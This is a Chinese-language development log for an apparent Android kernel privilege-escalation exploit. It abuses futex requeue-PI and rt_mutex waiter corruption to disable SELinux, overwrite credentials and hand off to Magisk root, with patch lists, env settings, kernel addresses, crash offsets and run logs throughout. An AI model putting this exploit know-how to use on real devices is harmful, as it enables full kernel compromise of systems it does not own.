> 历史研究记录（2026-10）。当前状态与构建步骤见根目录 `README.md`。

# app 域现状（2026-10-24 04:3x）

## 一、已经做到的

**app 域（uid 10096 / untrusted_app）第一次把整条链跑完，设备不死**：

```
binary  gl274 = PATCHES 0001..0019
env     GHOSTLOCK_CORE=3;GHOSTLOCK_W2_SECOND_FRESH=0
W1  Write 1 complete（enforce=0）
W2  cred attempt 1 → child is root!
W2b repair init_cred+4 → child uid after W2b = 0
W3  TIF_SECCOMP attempt 1/6 → route done   go_ack_us=2 restamps=26
W3  seccomp mode            → route done   go_ack_us=2 restamps=26
[T+44301ms] exploit complete        （设备 uptime 继续涨，没崩）
```

**perf 在 app 域是通的**（`perf task: … 888/1024 votes`）⇒ 旧的「app 域拿不到 perf、
必须走 shizuku」结论作废：14:56 那个 `errno=13` 更可能是 enforcing 期的 SELinux 拒绝。

## 二、为什么还没拿到会话

### 卡点 1：cred pair 没闭合，payload 按设计拒绝提交

```
cred pair never closed (cred=0 real=10096) -- refusing to commit credentials
(that would BUG kernel/cred.c:459)
```

`cred` 指针被 W2 写成 init_cred（uid=0），`real_cred` 还是旧的 ⇒ 任何 `commit_creds`
都会 `BUG_ON(task->cred != old)`。所以 **second shot（写 real_cred）是必需的**，不能跳过。

### 卡点 2：second shot 一打就崩，而且和 W2-cred 共用一堵墙

| 尝试 | 结果 |
|---|---|
| 默认（second shot on，app273） | `W2: real_cred (fresh page)` 崩：`+0x1b0`、`x27=0x2b3b57f9f9`、**FSC=0x21 对齐错** |
| `GHOSTLOCK_OWNER_POOL=1` | **W1 就崩**：`x27=0x6ba`，同样对齐错 ⇒ 池里的 task 不能当 owner |
| 补丁 0020：slot0 改用 child_task | 两发都在**更早的 W2-cred** 崩/未落地，没走到 second shot ⇒ **未验证** |

代码里已经写明这条路的历史：池关闭时回退 `set_route_owners(init_task, child_task)`，
而 `init_task` 已被 W2-cred 走过一次，树里留着上一跳的陈旧 waiter ⇒ 文档过的 `+0xfa8`
家族。我们测到的 `+0x1b0 + 对齐错 + 垃圾锁值` 是同一族的另一个落点。

### 附带的波动：W2-cred 本身不稳

同一 binary、同一 env：

- app274：W2 cred **attempt 1 就中**；
- gl275 的一发：W2 cred **attempt 1..4 全部 `child uid = 2000 -- NOT rooted`**，第 5 次崩。

⇒ 在修 second shot 之前，**W2 的落地率本身要先稳**，否则任何 second-shot 实验都会被噪声淹没。

## 三、这轮新增的补丁与依据

| 补丁 | 内容 | 依据 |
|---|---|---|
| 0016 | `GHOSTLOCK_MCAST_SLACK_US`（stamp 后纯用户态延时） | 用来证伪「4 ms 必死」，结果确实是伪 |
| 0017 | `go→ack` / `go→done` 计（`cntvct_el0`，纯用户态） | 实测 ack 3–20 µs，偶发 3.8 ms |
| 0018 | **看到 ack 立刻停 restamp** | `waiter->lock=0` 就是 restamp 在 walk 期间写出来的 |
| 0019 | **写入在飞时不点火**（`mcast_stamp_quiet`） | 关掉「最后一次 restamp 与 walk 重叠」窗口 |
| 0020 | second shot 的 slot0 换成 `child_task` | 避开 init_task 的陈旧树（**待验证**） |

## 四、下一步（按顺序，不跳）

1. **先把 W2-cred 的落地率测出来**（同一 binary 连打 4 发 `--w1-only` 式的单 W2 不好做，
   用全链但只看 W2 行），把"1/1 中"和"0/4 中"这两种发次分开，找出差别在 owner 还是 consumer。
2. **再验 0020**：找一个 W2 一次就中的发次，让它继续走到 second shot，看 `x27` 是否变成
   合法值（不再是垃圾/对齐错）。
3. 若 0020 不行，third owner 候选只有"本进程新建且**当前阻塞在我们那把锁上**"的线程——
   这需要先弄清 `waiter_task` 被 stamp 进 waiter 后，walk 对它做了什么（读 `util.c:1700-1760`
   与 `set_route_owners` 的完整语义）。

---

## 五、04:5x 两个新事实（都会影响所有后续判断）

### 1. survivable log 是**追加**的，必须按最后一次 `exploit start` 切段

我先前拿 `grep '=== W'` 读全文件，把**上一发**的 `route owners slot0=init_task` 当成本发的结果，
差点得出"补丁 0021 没生效"的错误结论。实际最后一发（app276）只走到 W1 就崩了。

**纪律**：读 payload 日志一律
`L=$(grep -an 'exploit start' <log> | tail -1 | cut -d: -f1); tail -n +$L <log>`

### 2. W1 的 owner 是谁，取决于 **perf leak 能不能做**，而 leak 又取决于当时是不是 permissive

```
enforce=1（刚开机 / phase A）  → perf_event_open 被 SELinux 拒 → g_leaked_current=0
                              → W1 的 slot0 回退 init_task
                              → init_task 是"一次性"owner：再走一次就撞陈旧 waiter
enforce=0（W1 已落地 / phase B）→ leak 成功（`perf task: … 888/1024 votes`）→ 每发都有新 owner
```

这解释了两件一直看着矛盾的事：
- 为什么 app 两阶段流里 phase B 的 W2/W2b/W3 都能落（那时已经 permissive，leak 可用）；
- 为什么单发全链（shell 域）时好时坏：W1 在 enforcing 下只能用 init_task，
  **第一次通常能落，一旦要重试，第二次走的就是被自己污染过的 init_task ⇒ `+0x1b0` 对齐错**。

### 3. 因此 next-action 变了

不是先调 W2 的 owner（0021 仍待验证），而是：
**W1 在 enforcing 下的 owner 只有 init_task，所以 W1 必须"一次成功或干净退出"**。
`GHOSTLOCK_INIT_TASK_ONCE=1` 正是把这个"第二次必崩"变成"第二次直接拒绝"的开关——
先用它把崩溃换成可控失败，再谈提高 W1 一次成功率。

---

# 2026-10-24 15:2x：shizuku 链路"被回滚打没"是错的——gl268 原样复跑，链走通到 W2b

## 0. 先钉死"那一版"是哪一个

用户指出 shizuku 链路本来完全可用、直接打到 magisk。证据链：

- 成功样本：`rn-s6-app.log`(10-23 13:46)、`rn-s7-app.log`(10-23 13:56)，
  提交 `58d8bbe`（"s7 hits the acceptance criterion -- magiskd running as root, bare
  'su -c id' returns u:r:magisk:s0; series won 2-0 (s6, s7)"）。
- **`58d8bbe` 时的 PATCHES 集 = 0001–0014，没有 0015**（`git ls-tree 58d8bbe:work/PATCHES/`），
  而当时磁盘上的配方与现在**逐键相同**（`OWNER_POOL=1`/`SECOND_FRESH=1`/`CORE=3`/
  `MAX_ATTEMPTS=5`/`SETTLE_MINMS=90000` 全一致）。
- 日志指纹印证：s6/s7 的 W1 是 `target=0xffffff8002d240f8`（无 0015），现在是 `...f4`（有 0015）；
  W1 attempts 是 `1/5`，现在是 `1/15`。
- 10-23 12:25 之后、16:47 之前没有新构建 ⇒ **s6/s7 跑的就是 gl268**。
- 重建验证：`git archive 58d8bbe` 取 PATCHES+build_payload.sh，配当前只读基线
  ⇒ `gls7rebuild` 与 `gl268` **逐字节相同**（sha256 `cc06729bc47f195a…`，2487392 B）。
  帧几何仍 `0x2000+0x580`；指纹差异只有补丁 0007/0009 的预期项（CHILD_AUTOROOT、W2b +8→+4）。

⇒ **"回滚打没了 shizuku"这个前提不成立：回滚后缺的不是能力，是那一个二进制。**

## 1. gl268 原样复跑（res286，15:13）：W1→W2→W2b 全落地，设备活着

```
W1: SELinux attempt 1/5   prepare_kernel_page retry 1/12、retry 2/12，attempt=3 +8814ms ok
  mcast route won → Write 1 complete → [ckpt] enforce=0 -- write LANDED
W2: cred attempt 1/5 → child is root!
W2b: repair init_cred+4 attempt 1/5 → W2b repair routed=1
[+] no app seccomp filter (adb/shell flow); skipping W3
[*] [T+147373ms] exploit complete
<b> payload exited code=0
```

设备事后体检**全绿**：`dmg_sig=0`（无 `called before initial load_policy`）、
`pid1=u:r:init:s0`、`pid2=u:r:kernel:s0`、`self=u:r:shell:s0`、
`system_server=u:r:system_server:s0`、新建 inode 有 `u:object_r:shell_data_file:s0`。

## 2. 唯一失败点：second shot 的 witness 页归属 5/5 MISS

```
res286: witness[W2: real_cred (fresh page)]: flags=0x8080 slab=1 buddy=0 -> MISS(slab)
        flags=0x0400 slab=0 buddy=1                        -> MISS(buddy)   ×5 全拒
        ⇒ cred pair never closed (cred=0 real=2000) ⇒ 拒绝提交
        ⇒ magisk handoff ok=false / no live root channel
s7    : witness[W2: real_cred (fresh page)]: flags=0x8000 slab=0 buddy=0 chead=1 -> HIT
        ⇒ waited 9000ms for the cred pair (cred/real_cred now match)
        ⇒ payload creds normalised to uid=0 gid=0
        ⇒ second shot (fresh page) routed=1 (verified=1) / beacon lead_uid=0
```

witness 的 HIT 判据 = `slab==0 && buddy==0`（页被 frag 直接占住，不在 slab/buddy 系统里）。
res286 的目标页全在 slab（compound head + PG_slab）或 buddy ⇒ **喷洒的 frag 没落到那一页**。

## 3. 已排除的差异（都不是回归）

| 候选 | 实测 |
|---|---|
| 二进制 | gls7rebuild == gl268 **逐字节** |
| 配方 | 与 `58d8bbe` 逐键相同 |
| trim | s7 `MemFree 21504 -> 323228`，res286 `15856 -> 322736`（差 0.15%） |
| settle | res286 `firing: cpu-kwork-ji/s=11 (best=11) after 90000ms, 18 samples`，落在历史 doors 区间（kwork<=49） |
| SELinux 损坏 | `dmg_sig=0`，八项体检全绿 |

**剩下的一项就是 reclaim 抽签**：res286 的 W1 要 retry 2 次才回收成功（s7 一次），
second shot 的目标页 `pfn=9754c` 在 attempt 1 和 attempt 3 重复出现（同一块 slab compound 页），
另三次落在 buddy。这不是配方/二进制/ settle 能解释的，是喷洒能不能把目标页从 slab/buddy 抢过来。

## 4. 下一步（判据事先写死）

单变量重跑同一 gl268 + 同一配方，判据：
1. `witness[W2: real_cred (fresh page)] ... -> HIT`（至少一发）；
2. `second shot (fresh page) routed=1 (verified=1)`；
3. `payload creds normalised to uid=0 gid=0`；
4. `magisk handoff ok=true` / `su -c id` → `u:r:magisk:s0`。
若再次 5/5 MISS，则 reclaim 有系统性回归，下一个变量是 `GHOSTLOCK_FLUSH/PRESTEAL/PAIRS`
与"second shot 为什么总命中同一块 slab compound 页"。

---

# 2026-10-24 15:29 ★★★ shizuku 链路已恢复：gl268 复跑拿到 `u:r:magisk:s0`

## 判据（res287，同一 gl268 + 同一配方，单变量重跑）

```
witness[W2: real_cred (fresh page)]: page=ffffff80628fc000 pfn=a28fc
    flags=0000000000008000 slab=0 buddy=0 chead=1 -> HIT      ← res286 是 5/5 MISS
mcast route won seq=1 walk#4
second shot (fresh page) routed=1 (verified=1)
payload creds normalised to uid=0 gid=0
W2 witness: beacon lead_uid=0 -- child_task really is uid 0
[GLROOT] shell up → uid=0(root) ... context=u:r:kernel:s0
[GLROOT] payload: doors open
[su root-caller] rc=0 out=[uid=0(root) gid=0(root) groups=0(root) context=u:r:magisk:s0]
su -c id -> rc=0 out=[uid=0(root) gid=0(root) groups=0(root) context=u:r:magisk:s0]
magiskd=2
magisk handoff ok=true home=/data/local/tmp
```

**⇒ res286 的 5/5 MISS 是 reclaim 抽签，不是回归。** 同一二进制、同一配方，第二发即 HIT。
回滚没有打没任何能力；此前缺的只是"该用哪一个二进制"这个信息。

## 结论：shizuku 域的交付二进制是 gl268（PATCHES 0001–0014）

三条独立证据（`git ls-tree 58d8bbe:work/PATCHES/` = 0001–0014 无 0015；日志指纹
`target=…f8` / `attempts 1/5`；10-23 12:25→16:47 无新构建）+ 重建逐字节相同
（sha256 `cc06729bc47f195a`，2487392 B）+ 端到端复现 magisk:s0。

**该二进制不含 0015**，所以它的 W1 走 `target=0xffffff8002d240f8`（不是 0015 的 `f4`）。
`initialized` 未被破坏的实测依据：`dmg_sig=0`（dmesg 无 `called before initial load_policy`）、
`pid1=u:r:init:s0`、`pid2=u:r:kernel:s0`、新建 inode 有正确标签。
（与 da59bd4 "mcast 必清零 initialized" 的算术结论不符 —— 该结论在这台机器的
此路径上被实测推翻，待下次单独核。）

## 备份与边界

- 二进制本身不入库（既有纪律），由 `_s7` 环境可复现：`git archive 58d8bbe` 的
  PATCHES + build_payload.sh + 只读基线 ⇒ 逐字节 gl268。
- 现有 `gl268`（10-23 12:25）与 `gl268-verify`（= gls7rebuild）均在 `work/`，
  两者 sha256 相同；设备当前安装的是 `gl268-verify` 打包的 APK。

---

# 2026-10-24 15:3x–15:5x ★★★ 连发 3-0：gl268 的验收已达成（干净重启 ×3）

| 局 | second shot witness | 最终判据 |
|---|---|---|
| res287 | attempt 1 **HIT** | `su -c id`=`u:r:magisk:s0`、`magiskd=2`、`handoff ok=true` |
| res288 | attempt 1 **MISS(no-chead)** → attempt 2 HIT | 同上（`magiskd=2`） |
| res289 | attempt 1 **MISS(buddy)** → attempt 2 HIT | 同上（`magiskd=1`） |

**三局全部：`payload creds normalised to uid=0 gid=0` → `[GLROOT] doors open` → `shell up` →
`su -c id` rc=0 `u:r:magisk:s0` → `magisk handoff ok=true`。** 设备三局后都健康：
`dmg_sig=0`、`self=u:r:shell:s0`、`setprop rc=0`、`magiskd` 进程在跑。

### 新事实：witness 的 HIT 判据是三位，不是两位
```
MISS(no-chead) : flags=0x582c slab=0 buddy=0 chead=0   ← 新类型，res288 attempt 1
MISS(slab)     : flags=0x8080 slab=1 buddy=0 chead=1
MISS(buddy)    : flags=0x0400 slab=0 buddy=1 chead=0
HIT            : flags=0x8000 slab=0 buddy=0 chead=1
```
即 `slab==0 && buddy==0 && chead==1`（compound head 且被 frag 占住）才算我们的页。

### 模式：第一发抽签，第二发基本都 HIT
三局的 second shot 都是 **attempt 1 MISS → attempt 2 HIT**（res287 例外，attempt 1 直接 HIT）。
⇒ witness 拒绝 + `retry_write_stage()` respray 这个组合是有效的：
  一次 MISS 不是失败，是换页重抽的成本。`MAX_ATTEMPTS=5` 的余量够用（实测 2 发内必中）。

---

# 2026-10-24 19:3x ★ SKU 边界：本机 1.75 GB 是高配版，出货常规是 1 GB（Steve 指出）

**本机 `MemTotal = 1816976 kB`（dumpsys Total RAM 1,816,976K）。Steve 明确：这是高配版，
常规出货是 1 GB。** ⇒ 本文件里所有按**绝对内存**表述的结论只对这台成立。

## 与总内存无关、可带到 1 GB 的（有硬证据）

- **`MM_ORDER=2`**：`/proc/slabinfo` 实测 `mm_struct 475 620 1024 16 4`
  ⇒ objsize 0x400 × 16 objs/slab = 16 KB = 4 pages = order 2。
  该几何由 mm_struct 大小与 4 核的 SLUB `min_objects = 4*(fls(4)+1) = 16` 决定，
  **不含总内存项** ⇒ 1 GB SKU 上仍是 2。
- `percpu_pagelist_high_fraction = 0`（不按 zone 缩放）⇒ per-CPU page list 容量两边相同。
- CPU 掩码 0-3、`pin_to_core` 钳位、攻击几何（`run_exploit` 帧 0x2580）等均与总量无关。

## 会变的、1 GB 上必须重标或重验的

1. **buddy order-2 表的绝对长度**：recipe 里"深水区几百个块 ⇒ 目标轮不到；浅水区表短 ⇒ 轮得到"
   是按空闲页**绝对数**算的。1 GB 同样负载下空闲页更少 ⇒ 表更短 ⇒ 深水区更早到来。
2. **`FLUSH=0` / `PRESTEAL=0`（AFU 配方）**：其目的是不让目标 free 被冲进 buddy，
   在 1 GB 上可能更不够、也可能刚好更有效——方向不定，实测前不许外推。
3. **`PAIRS=48` / `PRESTEAL_PAIRS=40`**：喷洒规模是否仍合适，要重标。
4. **"AFU 剩 11–30 MB 能成"这个绝对区间**：在 1 GB 上不成立，需重新量。
5. 后台进程内存画像会不同（1 GB 上系统会更早杀后台），trim 前后的 MemFree 曲线不可照搬。

## 现状与下一步

- shizuku 域 gl268 连发 3-0 是在**这台 1.75 GB**上取得的 ⇒ 结论标注为"高配版已验证"。
- 1 GB SKU 的验证需要第二台设备；在没有它之前，任何"能成/不能成"的判断都只能带 SKU 限定词。

---

# 2026-10-24 20:1x ★★ app 域两发（gl268）：崩点不同，且"卡在 W2"是错的——卡在 W2b

## 两发比对（`ROUTE=app` + gl268，二进制/配方与 shizuku 3-0 完全相同）

| 阶段 | app290 | app291 |
|---|---|---|
| W1（phase A） | ✅ `Write 1 complete` + 5/5 permissive | ✅ 同 |
| perf leak | ✅ `899/1024 votes, 33 discarded` | ✅ `866/891/854/867/855/884/780/852 votes` |
| owner pool | ✅ 7 tasks | ✅ 7 tasks |
| W2 cred | ❌ 死在 `heap spray start` 之后，未进 route | ✅ **`cred swap landed`**（walk#1 won） |
| W2b | 未到 | 进入，**perf 质量崩塌**：`78/65/889/64/65/868 votes`、`827 candidates near init_task discarded`、`owner pool: dropped 3 duplicate task(s)` → 4 tasks |
| 崩点 | `rt_mutex_adjust_prio_chain+0x1b0`、`x27=0`（waiter->lock 读成 NULL）、`x0=ffffff803d0e2400` | `rt_mutex_adjust_prio_chain+0x1364`、**`x27=ffffff804140a330`**（我们自己的页锁）、BRK #0x800 |

`+0x1364` 解码（沿用 app280 的 `cr1364.txt`）：`rt_mutex_top_waiter()` 的
`BUG_ON(w->lock != lock)`（rtmutex_common.h:118）。

## 三条修正

1. **"app 卡在 W2" 是错的**：app291 的 W2 cred 落地了（`cred swap landed`）。旧结论来自
   gl274/gl278/gl279 那几发，不适用于 gl268。
2. **"seccomp 拦 perf_event_open" 被推翻**：两发 perf leak 都是 `899/1024`、`866/1024`
   这个量级，owner pool 7 tasks 建成 ⇒ permissive 下 app 域 perf 完全可用。
   9800ebf 那条（permissive 后 seccomp 仍拒）在此工况不成立，待单独核。
3. **真正的卡点是 W2b 的 leaked-mm 回退**：shizuku 成功样本的 W2b 有
   `lock override: fake_lock=<leaked mm + 0x330>`（一把与 W2 不同的新锁）；app291 的 W2b
   **没有这行** ⇒ 回退到页内锁 ⇒ 树里留着不是我们的 waiter ⇒ BUG_ON。
   直接诱因是同一段的 perf 泄漏质量崩塌（827 个候选被丢弃 ⇒ 拿不到可信 leaked mm）。

## app 域剩下的硬差异（都不是 seccomp）

| 项 | app（untrusted_app） | shell（shizuku 路的 payload） |
|---|---|---|
| perf leak | ✅ 可用（899/1024） | ✅ 可用 |
| 线程数 | **30**（Compose/Kotlin UI + payload） | 少（纯 payload） |
| oom_score_adj | 0 | −1000 |
| label | `untrusted_app:s0:c96,c256,c512,c768` | `shell:s0` |
| W2b leaked mm | ❌ 拿不到（827 discarded） | ✅ 拿到 |

⇒ 下一个可证伪的变量：**W2b 为什么拿不到 leaked mm**。查
`candidates near init_task discarded` 的丢弃逻辑与 app 域 30 线程的关系
（线程多 ⇒ 更多 syscall ⇒ 更多 `rt_mutex_adjust_pi` 触发点，与两发的崩点族一致）。

---

# 2026-10-24 20:4x ★★★ app 域崩点的窗口定位：spray 内部，锁/stamp 不一致

## 定位过程（全部可复现）

1. `set_pselect_write_mode()` 只是两个赋值（util.c:364-367）⇒ 不可能是崩点。
2. `TIMER("  heap spray start")` 有**代打机制**（waiter 线程不能打日志，由 consumer 代打）
   ⇒ app291 没打出这行**不代表没到 spray**，实际崩在 `prepare_good_kernel_page()` 内部。
3. `prepare_good_kernel_page()` 的注释（fops.c:452）说它返回 **FRESH page + FRESH owners**
   ⇒ 阶段内不复用旧锁，app290/app291 都崩在 spray 期间这一条上。
4. app291 崩点的 `x27=ffffff804140a330` 在整个 payload.log 里**出现 0 次**
   （phase A 也没有）⇒ 它是 spray 内部刚生成的新锁，日志打出之前就崩了。
5. app 流 phase A 的 W1 指纹：`lock override: fake_lock=ffffff805c976f30 (= leaked mm + 0x330)`
   + `task=ffffff8002bc26c0`（**init_task**，与 enforcing 期 leak 受限一致）。

## 两发的共同点（同一个根因的两种表现）

| | app290 | app291 |
|---|---|---|
| 崩在 | W2 的 spray 期间（`heap spray start` 已打出） | W2b 的 spray 期间（TIMER 未打出） |
| PI walk 读到的 waiter->lock | `0`（NULL）⇒ `+0x1b0` | 另一把锁 ⇒ `+0x1364` `BUG_ON(w->lock != lock)` |
| 阶段关系 | 踩到 phase A（W1）留下的悬垂 waiter | 踩到 W2 留下的悬垂 waiter |

机制：CMP_REQUEUE_PI 的 EDEADLK 回滚把 `rt_waiter` 悬垂在 waiter 线程内核栈上
（fops.c:400 原文 `rt_waiter@sp+0x98`，绝对深度 `[Ein+0x250, Ein+0x358]`），并留在那把锁的
waiters 树上。**下一阶段的 spray 一布防（新的 CMP_REQUEUE_PI / 新锁），一次
`rt_mutex_adjust_pi` 就会读到它**——此时它的 `lock` 字段要么还没写全（0），要么写着
上一阶段的锁，于是分别得到 `+0x1b0` 与 `+0x1364` 两种崩点。

## 假设（可证伪，代码级）

**阶段切换时布防锁与 stamp 的 lock 槽不一致**：spray 用了新 leaked mm 的新锁入树，
而 stamp 里 `lock` 槽还是上一阶段的值（或反之）。shizuku 单发流 W2 won → W2b 之间没有
其他操作，全局 `fake_lock` 的更新时序"干净"；app 两阶段流在 W2 won 后还夹了一批
perf leak（`827 candidates discarded`）和 owner pool 重建，把窗口拉长并引入竞争。

**证伪/证实方法**：在阶段入口加一致性断言（布防 futex 地址 == stamp 的 lock 槽），
或在阶段切换时显式重置全局 `fake_lock`；若 app 域崩点从 `+0x1364` 变成断言命中，
假设成立。

---

# 2026-10-24 21:3x ★★★ 单发也崩 ⇒ 两阶段假设推翻；真差异是 leak 质量

## 实验（app292，gl268 单发全链，app 侧已改）

app 侧 `runTwoPhase()` 改为单次 `execRunner(MODE_JAILBREAK)`，`SKIP_W1=0`、不设任何额外开关。
日志确认生效：`single-shot: one exec, full chain, free retries (shell-route shape)`（21:28:51）。

**结果：同样崩**——W1 `Write 1 complete` + 5/5 permissive，然后
`rt_mutex_adjust_prio_chain+0x1b0`、`x27=0`、`x0=ffffff8041026c00`。

⇒ **"两阶段跨进程野指针"假设被推翻**（单进程同样崩）。嫌疑回到域本身。

## 新的硬差异（同二进制、同阶段，app vs shizuku）

| | app292（app 域） | res287（shizuku 3-0） |
|---|---|---|
| W1 前 leak | **`58/1024 votes, 961 candidates near init_task discarded`** | `816/1024 votes, 17 discarded` |
| W1 attempts | `1/15` | `1/5` |
| W1 owner | 那个 **58 票**的 leaked task | leaked task |

丢弃规则（main.c:1876，注释写明理由）：候选落在 **init_task ±512 MB**（`0x20000000`）内全部丢弃——
内核静态符号每次 syscall 被载入多个寄存器，天然比 `current` 骗更多票；真实 task_struct 在 slab
（实测 +733 MB / +916 MB）。961 个被丢 ⇒ app 域 enforcing 期的采样几乎全是内核映像区符号。

## 根因链（当前最佳）

1. app 域 enforcing 期 leak 采样质量崩塌（961 discarded ⇒ 候选几乎全是内核静态符号）；
2. 单发版仍拿剩下的 58 票垃圾地址当 W1 owner ⇒ W1 落地，但该 owner 的 PI 树/栈被 walk 后
   成为污染源；
3. 下一阶段 spray 重新布防，一次 `rt_mutex_adjust_pi` 读到残留 ⇒ `x27=0`（app292）或
   `BUG_ON(w->lock != lock)`（app291）。

两阶段 phase A 反而因祸得福：leak 全崩 ⇒ 回退 `init_task`（确定、干净的一次性 owner）。

## 下一步（可证伪）

给 leak 加**票数门**：votes 低于阈值就不许当 owner，回退 init_task。
预期单发全链形态变为：W1（enforcing，leak 差）→ `task=ffffff8002bc26c0`；
W1 won 后同进程继续，permissive 使 leak 质量恢复（app291 phase B 实测 854–884 votes）
→ W2/W2b/second 用真实 leaked task。
判据：W1 行出现 `task=ffffff8002bc26c0` 且 W2 的 `perf task:` 回到 800+ votes。

另记：app 域 W1 attempts 是 `1/15` 而 shizuku 是 `1/5`（recipe 写 `GHOSTLOCK_MAX_ATTEMPTS=5`）
⇒ app 侧某处仍在覆盖它（`Jailbreak.runnerEnv`？），待核。

---

# 2026-10-24 22:0x ★★ 票数门实验：门生效，假设死

补丁 0026（`work/_s7/work/PATCHES/0026-leak-vote-gate.patch`，构建 `gl268gate` 2487776 B
= gl268 +384 B，帧几何 `0x2000+0x580` 不变，指纹差异只有 0026 新增两行）：

```c
const char *g = getenv("GHOSTLOCK_LEAK_MIN_VOTES");
long thr = (g && *g) ? strtol(g, NULL, 0) : 256;
if (thr > 0 && (long)best_cnt < thr) { pr_warning("leak vote gate: ..."); return 0; }
```

**实测（app293，单发 + 门）**：
```
leak vote gate: 86/1024 votes < 256 -- refusing this owner, caller falls back   ×3
W1 mcast route enter walk#1 ... task=ffffff8002bc26c0        ← 回退 init_task（门生效）
Write 1 complete / 5/5 permissive                            ← W1 仍成功
W2 前 leak 大部分恢复：857/845/885/848/878 votes（少数 86/91 被门拒），owner pool: 3 tasks
崩：rt_mutex_adjust_prio_chain+0x1364，x27=ffffff8002e73f30  ← init_task 同区（+2.7 MB）
```

## 判决

1. **票数门工作正常**（拒绝 <256 票、回退 init_task、permissive 后 leak 恢复 800+）——
   机制本身可复用。
2. **“低票 owner 污染后续”假设被推翻**：W1 用 init_task（干净 owner）仍崩。
   ⇒ app 域的崩**与 owner 是谁、置信度多少无关**。
3. 崩点锁 `x27=ffffff8002e73f30` 落在**内核映像区**（init_task + 2.7 MB），不是我们的页锁
   ⇒ 依然是“PI walk 走到一把不是我们的锁，树上挂着我们的 waiter”。

## 已排除的假设（今天全部实测过）

| 假设 | 判决 |
|---|---|
| seccomp 拦 perf | ❌ app 域 perf 866-899 votes、7 owner 池 |
| 两阶段跨进程野指针 | ❌ 单发同样崩 |
| 低票 owner 污染 | ❌ 回退 init_task 仍崩 |
| W1 是墙 | ❌ 每发 W1 都一次落地 |

## 剩下未分的域差异（都在进程环境，不在代码路径）

uid 10096 vs 2000；SELinux `untrusted_app:s0:c96,c256,c512,c768` vs `shell:s0`；
`oom_score_adj` 0 vs −1000；父进程 ExploitService vs shizuku server。

**下一个可测变量**：app payload 进程的 **cgroup/cpuset**。`untrusted_app` 通常被放进
受限的 cpuset/cpu cgroup，若 consumer 线程拿不到与 shizuku（shell，top-app cpuset）相同的
CPU 时间，race 的 stamp/walk 时序就会错，正是“walk 走到非我们的锁”的成因。
测法：payload 存活时读 `/proc/<pid>/cgroup`、`Cpus_allowed_list`、`oom_score_adj`，
与 shizuku 发次同项对比。

---

# 2026-10-24 23:4x ★★★ seccomp 与 LMK 双双结案：环境差异全部排除

## 补丁 0028（syscall 探针，`gl268probe` 2489248 B，帧 `0x2000+0x580`）

`main()` 的 env dump 里加三个 errno 探针（不改变行为：SCHED_NORMAL + 零值 sched_attr
就是线程当前状态）。`sched_setattr` bionic 没有声明，按 5.15 arm64 ABI 自建结构体走
`syscall(__NR_sched_setattr, ...)`。

**app296 实测**：
```
self probe: sched_setattr      rc=0  errno=0      ← 放行（race 真正用的就是这个）
self probe: setpriority        rc=0  errno=0      ← 放行
self probe: sched_setscheduler rc=-1 errno=22     ← EINVAL（探针传了 NULL），不是 EPERM
```
⇒ **seccomp 不拦 race 的关键 syscall**（EPERM 才是 seccomp/SELinux 拒的签名）。
配合之前的 perf 实测（866-899/1024 votes），seccomp 在本漏洞路径上**完全不设防**。

## LMK：修好的 logcat 第一次抓到，杀的不是我们

hot.sh 过滤修复（`40f2b12`）后，app296 的 pre.log 里出现：
```
lowmemorykiller: Kill 'com.qualcomm.qti.poweroffalarm' (2620), uid 10067,
                 oom_score_adj 999 to free 57908kB ... reason: device is not responding
```
⇒ lmkd 杀的是 `oom_score_adj 999` 的第三方进程，我们的 payload（oom=0）排在它后面。
**Steve 的判断正确：与 LMK 无关。** 内核侧（pstore）同样零 LMK 记录。

## app296 崩点

`rt_mutex_adjust_prio_chain+0x1364`，`x27=ffffff8054e2b730`（**我们自己的页锁**）
⇒ 该锁的 waiters 树里挂着不是我们的 waiter。

## 结论：环境差异已全部实测排除

| 差异 | 判决 | 证据 |
|---|---|---|
| seccomp 拦 perf / sched | ❌ | 899 votes；sched_setattr rc=0 |
| oom_score_adj | ❌ | app 域写不了（回读 0）；且 LMK 不杀我们 |
| cpuset | ❌ | `Cpus_allowed_list: 0-3`，与 shell 同 |
| 线程数 | ❌ | 都是单线程起家 |
| 两阶段 / 单发 | ❌ | 同样崩 |
| owner 置信度 | ❌ | init_task W1 仍崩 |
| LMK | ❌ | 杀的是 oom=999 的别的进程 |

**剩下只有 `uid 10096` 与 `label=u:r:untrusted_app:s0:c96,c256,c512,c768`**：
不可控，且尚无任何语义路径能把它们连到崩点（"walk 走到不是我们的锁/树里挂非我们的 waiter"）。

## 待用户决策的方向

1. 接受 Shizuku 作为 app 的 root 通道（gl268 已 3-0，工程上现成）；
2. 继续挖 uid/label 的内核语义路径（前景不明，需要内核级深挖）；
3. 收在这里，把排除清单固化为基线，下次带新信息再继续。

---

# 2026-10-25 00:4x ★★★ 纠错：base1 不是 app 域 —— app 域至今从未成功过任何一次

## 证据（读日志原文，不是引用二手记录）

```
rn-base1-app.log  10-13 21:20:30.406
  [+] startup context pid=4886 uid=2000 euid=2000 gid=2000 egid=2000
      boot_ms=227761 attr=u:r:shell:s0 enforce=1
```

**base1 的 payload 跑在 `uid=2000` / `u:r:shell:s0`——shell 域。**
它的链确实是真的（`payload creds normalised to uid=0 gid=0` →
`second shot (fresh page) routed=1 (verified=1)` → `W2 witness: beacon lead_uid=0` →
`[GLROOT] payload: doors open` → `su -c id` = `u:r:magisk:s0` → `magiskd=1`），
**但那是 shell 域的成功**，与 res287（10-24 的 shizuku 3-0）同一个域。

对照：
```
app295（真 app 域）  self env: label=u:r:untrusted_app:s0:c96,c256,c512,c768
                     self env: Uid: 10096 ...
```

## 错误的来源

`recipe/dace-5.15.144.env` 第 61-76 行原写：
> base1 (2026-10-13 21:20, **app 域**, 全链成功 + u:r:magisk:s0)
> 两者不是矛盾，是**两个域各自被验证过的形态**。本项目交付目标是 app 域 ⇒ 用 base1 的形态。

文件名 `rn-base1-app.log` 的 "app" 只是 hot.sh 的 TAG 后缀（ROUTE=app），**不是 payload 的实际域**。
已在该文件里逐行更正，并注明"app 域至今没有任何一次成功样本；两套 second-shot 形态都是 shell 域的"。

`MEMORY.md:65` 本来就是对的："真成功样本（base1/base2/rev3）**全是 shell 域**；
app 域最好 = `doors open`，`magisk:s0` 计数 0"——我今天读 recipe 而没回去核日志，才把错的当成了前提。

## 战略含义（必须记）

1. **app 域从未成功过任何一次**。今天 app 域的 7 发全崩（app290-296）是**一致的**，不是回归。
2. 因此"考古 base1 找 app 域回归"这个方向**不成立**——它考的是 shell 域的成功。
3. 今天真正产出的是**排除清单**（7 条环境假设全部实测排除），不是 app 域的能力证据。
4. **唯一被验证过的路径是 shell 域**：base1（10-13）与 res287-289（10-24，3-0）。
